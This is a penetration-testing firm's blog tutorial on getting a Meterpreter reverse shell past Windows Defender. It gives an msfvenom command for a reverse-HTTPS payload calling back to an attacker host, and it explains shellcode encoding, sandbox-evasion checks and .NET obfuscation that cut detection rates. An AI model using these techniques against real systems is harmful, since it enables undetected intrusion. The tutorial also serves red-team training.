Antivirus Evasion in general use signature-based and heuristics-based malware detection mechanisms. In this blog, we will learn and test some techniques to try and bypass such defences, and to get a fully functional meterpreter reverse shell from an updated Windows Server 2016 running Windows Defender. We will be utilizing multiple win32 APIs using C# and Platform Invoke.

For more details about win32 API and P/Invoke, refer to the following links:

> * https://docs.microsoft.com/en-us/dotnet/standard/native-interop/pinvoke/

> * https://www.c-sharpcorner.com/article/working-with-win32-api-in-net/

> * https://www.pinvoke.net/

To begin with, we are going to use a basic C# shellcode runner.

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/1fe71284-70f2-497f-9fa3-a34792ec973c)

For our shellcode, we are going to use [msfvenom](https://www.offensive-security.com/metasploit-unleashed/msfvenom/#:~:text=MSFvenom%20is%20a%20combination%20of,Standardized%20command%20line%20options).

`$ msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<ip/hostname> LPORT=443 EXITFUNC=thread -f csharp`

We can then compile the C# code generated above using [Visual Studio Community](https://visualstudio.microsoft.com/vs/community/) – an integrated development environment (IDE) from Microsoft.

Next, we’ll upload the payload to [antiscan.me](https://antiscan.me/). This site offers a scanning service against 26 AVs free of charge without distributing the results.

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/72168107-796f-4ac8-9224-5948760bd800)

As per the screenshot below, our payload got detected by 15/26 AVs.

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/3fde0e6d-5277-4075-a3a0-4ba1470a0305)

Raw meterpreter shellcodes are heavily fingerprinted by AV vendors. Signatures definitions are regularly updated by AV vendors and it’s no surprise our Portable Executable (PE) file got detected by a lot of AV vendors. The problem with signature-based detection is that it’s only capable of protecting against known viruses. We can bypass it by encoding/encrypting the raw shellcode and placing it along with a decoding/decryption routine in our final PE file.

We can improve our original payload by encoding the default meterpreter shellcode using either XOR or Caesar ciphers. Additionally, other methods like DES/AES can be used. Here, we are going to use Caesar cipher for encoding.

The encoding routine is shown in the screenshot below:

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/8bbe8376-febf-47a3-871d-dff9420f959b)

In the C# shellcode runner, we need to replace buf with our new encoded shellcode and add a decoding routine as seen in the screenshot below:

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/a0d6cd03-d91a-411f-b891-069fe3395aee)

After compiling, we can upload our PE file to [antiscan.me](https://antiscan.me/) and check how it fares.

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/6de24d15-a6d0-45dd-b929-5ab2b09be2fd)

Our payload got detected by 10/26 AVs. We can also try other encoders or even mix-and-match some together to get different results. However, the detection rate is still high.

We will now move towards heuristics-based detection bypass and sandbox evasion. Unknown applications get executed in a virtual sandbox environment before being allowed to execute natively. The virtualized sandbox tries to mimic the native OS but it’s not perfect. Specifically, some rarely used win32 APIs are not emulated properly inside the sandbox or return different values inside a sandbox when compared to those that run on native windows. [VirtualAllocExNuma](http://www.pinvoke.net/default.aspx/kernel32/VirtualAllocExNuma.html) and [FlsAlloc](http://www.pinvoke.net/default.aspx/kernel32/FlsAlloc.html) are two examples of non-emulated APIs. It’s worth researching on other APIs (from [pinvoke.net](https://pinvoke.net/)) and find more non-emulated APIs.

Next, we’ll add these modifications to our code using the C# signatures for the APIs from [pinvoke.net](https://pinvoke.net/).

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/746ab41a-94da-4fc1-b543-265efcb9740f)

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/a2b0bde8-c7e8-410f-9876-32d56ed22bba)

Some other methods for sandbox detection/evasion are below:

> * **Verifying PE file names:** Sandboxed environment may change the EXE filename.

> * **Verifying Machine Hostname:** Sandboxed environment may change our hostname.

> * **Sending a web request to a non-existing domain:** Sandboxed environment may simulate this request with a 200 OK response code even if the domain does not exist.

> * **Calling Sleep function:** Sandboxed environment may fast-forward through a sleep call.

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/b48be4c9-b547-4ed9-8762-9b0aa118e0f8)

After adding these modifications, we can compile our program. [ConfuserEx 2](https://mkaring.github.io/ConfuserEx/) is a great open-source tool for obfuscating .NET applications. For more details, see [this blog.](https://medium.com/@markmotig/quick-introduction-to-confuserex-ce373553138f)

After using ‘ConfuserEx’ on our payload in aggressive mode, we can upload the resulting executable to [antiscan.me](https://antiscan.me/).

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/08cf194d-8ae6-4a14-91ba-df1137c5ec7d)

Our payload got a pretty good detection rate of 3/26. There is room for improvement by researching on more non-emulated APIs, adding more sandbox evasion techniques and by using different encryption/decryption routine for our meterpreter shellcode.

Now, to test the final payload on an updated Windows Server 2016 with real-time and cloud-based protections turned on.

We’ll set up a metasploit listener on a remote machine.

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/6a2ce8ba-7d7a-472f-802e-6823723025e1)

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/a6b19ae8-6ae7-43df-858d-b96767d45606)

Next, run the executable from Windows Command Prompt (cmd). We immediately get a ‘NameResolutionFailure’ error due to a web request that was made to a non-existing domain (one of our sandbox evasion techniques). Note that this is working as intended. We wait a few seconds for our sleep function to finish. Going back to our remote machine, we get a meterpreter session!

![image](https://github.com/Redfox-Secuirty/Antivirus-Evasion-Pt.-1-/assets/173128884/dbe310ef-9069-45fe-9235-397056722ef9)

While we got a meterpreter session and successfully bypassed Windows Defender, this technique requires us to write files on disk. This is not ideal in all situations. We can run exploits entirely in memory using Windows PowerShell, which involves tackling another Windows protection, AMSI.  But that’s a topic for another time.  Until then, stay safe and hack responsibly!

Part 2 of our Antivirus Evasion series is up. You can view it [here](https://redfoxsec.com/antivirus-evasion-part-2/).

By partnering with Redfox Security, you’ll get the best security and technical skills required to execute an effective and thorough penetration test. Our offensive security experts have years of experience assisting organizations in protecting their digital assets through [penetration testing services](https://redfoxsec.com/services/). To schedule a call with one of our technical specialists, call 1-800-917-0850 now.

[Redfox Security](https://redfoxsec.com/) is a diverse network of expert security consultants with a global mindset and a collaborative culture. If you are looking to improve your organization’s security posture, [contact us](https://redfoxsec.com/contact-us/) today to discuss your security testing needs. Our team of security professionals can help you [identify vulnerabilities and weaknesses in your systems and provide recommendations to remediate them](https://redfoxsec.com/services/).

“Join us on our journey of growth and development by signing up for our comprehensive [courses](https://training.redfoxsec.com/).“